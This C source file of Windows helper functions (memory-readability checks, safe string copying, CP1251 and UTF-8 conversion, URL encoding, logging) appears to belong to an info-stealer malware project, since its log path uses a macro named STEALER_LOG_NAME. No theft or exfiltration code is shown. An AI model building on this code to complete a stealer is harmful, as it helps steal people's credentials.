#include "util.h"
#include "config.h"

#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <ctype.h>

int is_readable(const void *ptr, size_t size) {
    const unsigned char *p = (const unsigned char *)ptr;
    size_t left = size;

    if (!ptr) return 0;
    if (size == 0) return 1;

    while (left > 0) {
        MEMORY_BASIC_INFORMATION mbi;
        SIZE_T got = VirtualQuery(p, &mbi, sizeof(mbi));
        size_t chunk;

        if (got != sizeof(mbi)) return 0;
        if (mbi.State != MEM_COMMIT) return 0;
        if (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) return 0;

        chunk = (size_t)((const unsigned char *)mbi.BaseAddress + mbi.RegionSize - p);
        if (chunk == 0) return 0;
        if (chunk > left) chunk = left;
        p += chunk;
        left -= chunk;
    }
    return 1;
}

int safe_copy_str(char *dst, size_t dst_cap, const char *src) {
    size_t i = 0;

    if (!dst || dst_cap == 0) return 0;
    dst[0] = 0;
    if (!src) return 0;
    if (!is_readable(src, 1)) return 0;

    while (i + 1 < dst_cap) {
        char c;
        if ((((ULONG_PTR)(src + i)) & 0xFFF) == 0 && !is_readable(src + i, 1))
            break;
        c = src[i];
        if (c == 0) break;
        dst[i] = c;
        i++;
    }
    dst[i] = 0;
    return (int)i;
}

int safe_copy_wstr(wchar_t *dst, size_t dst_cap, const wchar_t *src) {
    size_t i = 0;

    if (!dst || dst_cap == 0) return 0;
    dst[0] = 0;
    if (!src) return 0;
    if (!is_readable(src, sizeof(wchar_t))) return 0;

    while (i + 1 < dst_cap) {
        wchar_t c;
        if ((((ULONG_PTR)(src + i)) & 0xFFF) < sizeof(wchar_t) &&
            !is_readable(src + i, sizeof(wchar_t)))
            break;
        c = src[i];
        if (c == 0) break;
        dst[i] = c;
        i++;
    }
    dst[i] = 0;
    return (int)i;
}

int wide_to_utf8(const wchar_t *in, char *out, size_t out_cap) {
    int n;

    if (!out || out_cap == 0) return 0;
    out[0] = 0;
    if (!in) return 0;
    n = WideCharToMultiByte(CP_UTF8, 0, in, -1, out, (int)out_cap, NULL, NULL);
    if (n <= 0) {
        out[0] = 0;
        return 0;
    }
    out[out_cap - 1] = 0;
    return n - 1;
}

int cp1251_to_utf8(const char *in, char *out, size_t out_cap) {
    wchar_t wbuf[2048];
    char tmp[2048];

    if (!out || out_cap == 0) return 0;
    out[0] = 0;
    if (!in) return 0;

    lstrcpynA(tmp, in, (int)sizeof(tmp));
    if (!MultiByteToWideChar(1251, 0, tmp, -1, wbuf, (int)(sizeof(wbuf) / sizeof(wbuf[0])))) {
        if (!MultiByteToWideChar(CP_ACP, 0, tmp, -1, wbuf,
                                 (int)(sizeof(wbuf) / sizeof(wbuf[0]))))
            return 0;
    }
    return wide_to_utf8(wbuf, out, out_cap);
}

int url_encode(const char *in, char *out, size_t out_cap) {
    static const char hex[] = "0123456789ABCDEF";
    size_t o = 0;
    const unsigned char *p = (const unsigned char *)in;

    if (!out || out_cap == 0) return 0;
    out[0] = 0;
    if (!in) return 0;

    while (*p && o + 1 < out_cap) {
        unsigned char c = *p++;
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
            (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.' || c == '~') {
            out[o++] = (char)c;
        } else {
            if (o + 3 >= out_cap) break;
            out[o++] = '%';
            out[o++] = hex[(c >> 4) & 0xF];
            out[o++] = hex[c & 0xF];
        }
    }
    out[o] = 0;
    return (int)o;
}

void now_local_string(char *out, size_t out_cap) {
    SYSTEMTIME st;

    if (!out || out_cap == 0) return;
    GetLocalTime(&st);
    _snprintf(out, out_cap, "%04u-%02u-%02u %02u:%02u:%02u",
              st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    out[out_cap - 1] = 0;
}

int get_module_dir(HMODULE mod, char *out, size_t out_cap) {
    char path[MAX_PATH];
    DWORD n;
    char *slash;

    if (!out || out_cap == 0) return 0;
    out[0] = 0;

    n = GetModuleFileNameA(mod, path, (DWORD)sizeof(path));
    if (n == 0 || n >= sizeof(path)) return 0;
    path[sizeof(path) - 1] = 0;

    slash = strrchr(path, '\\');
    if (slash) *(slash + 1) = 0;
    else path[0] = 0;

    lstrcpynA(out, path, (int)out_cap);
    return (int)strlen(out);
}

void trim_inplace(char *s) {
    char *start;
    size_t len;

    if (!s) return;
    start = s;
    while (*start == ' ' || *start == '\t' || *start == '\r' || *start == '\n')
        start++;
    if (start != s) memmove(s, start, strlen(start) + 1);

    len = strlen(s);
    while (len > 0) {
        char c = s[len - 1];
        if (c == ' ' || c == '\t' || c == '\r' || c == '\n') s[--len] = 0;
        else break;
    }
}

void truncate_utf8(char *s, size_t max_bytes) {
    size_t len, cut;

    if (!s) return;
    len = strlen(s);
    if (len <= max_bytes) return;
    cut = max_bytes;
    while (cut > 0 && (((unsigned char)s[cut]) & 0xC0) == 0x80)
        cut--;
    s[cut] = 0;
}

static int lower_ascii(int c) {
    if (c >= 'A' && c <= 'Z') return c + ('a' - 'A');
    return c;
}

int starts_with_ci(const char *s, const char *prefix) {
    if (!s || !prefix) return 0;
    while (*prefix) {
        if (lower_ascii((unsigned char)*s) != lower_ascii((unsigned char)*prefix))
            return 0;
        s++;
        prefix++;
    }
    return 1;
}

int equals_ci(const char *a, const char *b) {
    if (!a || !b) return 0;
    while (*a && *b) {
        if (lower_ascii((unsigned char)*a) != lower_ascii((unsigned char)*b))
            return 0;
        a++;
        b++;
    }
    return *a == 0 && *b == 0;
}

int contains_ci(const char *haystack, const char *needle) {
    size_t nlen;

    if (!haystack || !needle) return 0;
    nlen = strlen(needle);
    if (nlen == 0) return 1;
    for (; *haystack; haystack++) {
        size_t i;
        for (i = 0; i < nlen; i++) {
            if (lower_ascii((unsigned char)haystack[i]) !=
                lower_ascii((unsigned char)needle[i]))
                break;
        }
        if (i == nlen) return 1;
    }
    return 0;
}

static int g_debug_log = 0;
static char g_log_path[MAX_PATH] = {0};

void debug_log_init(int enabled, const char *dir) {
    g_debug_log = enabled ? 1 : 0;
    g_log_path[0] = 0;
    if (dir && dir[0]) {
        _snprintf(g_log_path, sizeof(g_log_path), "%s%s", dir, STEALER_LOG_NAME);
        g_log_path[sizeof(g_log_path) - 1] = 0;
    }
}

void debug_log(const char *fmt, ...) {
    char line[1200];
    char ts[40];
    DWORD written = 0;
    HANDLE h;

    if (!g_debug_log || !g_log_path[0]) return;

    now_local_string(ts, sizeof(ts));
    _snprintf(line, sizeof(line), "[%s] ", ts);
    line[sizeof(line) - 1] = 0;
    {
        size_t used = strlen(line);
        va_list ap;
        va_start(ap, fmt);
        _vsnprintf(line + used, sizeof(line) - used, fmt, ap);
        va_end(ap);
        line[sizeof(line) - 1] = 0;
    }
    {
        size_t len = strlen(line);
        if (len + 2 < sizeof(line)) {
            line[len++] = '\r';
            line[len++] = '\n';
            line[len] = 0;
        }
    }

    h = CreateFileA(g_log_path, FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE,
                    NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        WriteFile(h, line, (DWORD)strlen(line), &written, NULL);
        CloseHandle(h);
    }
}
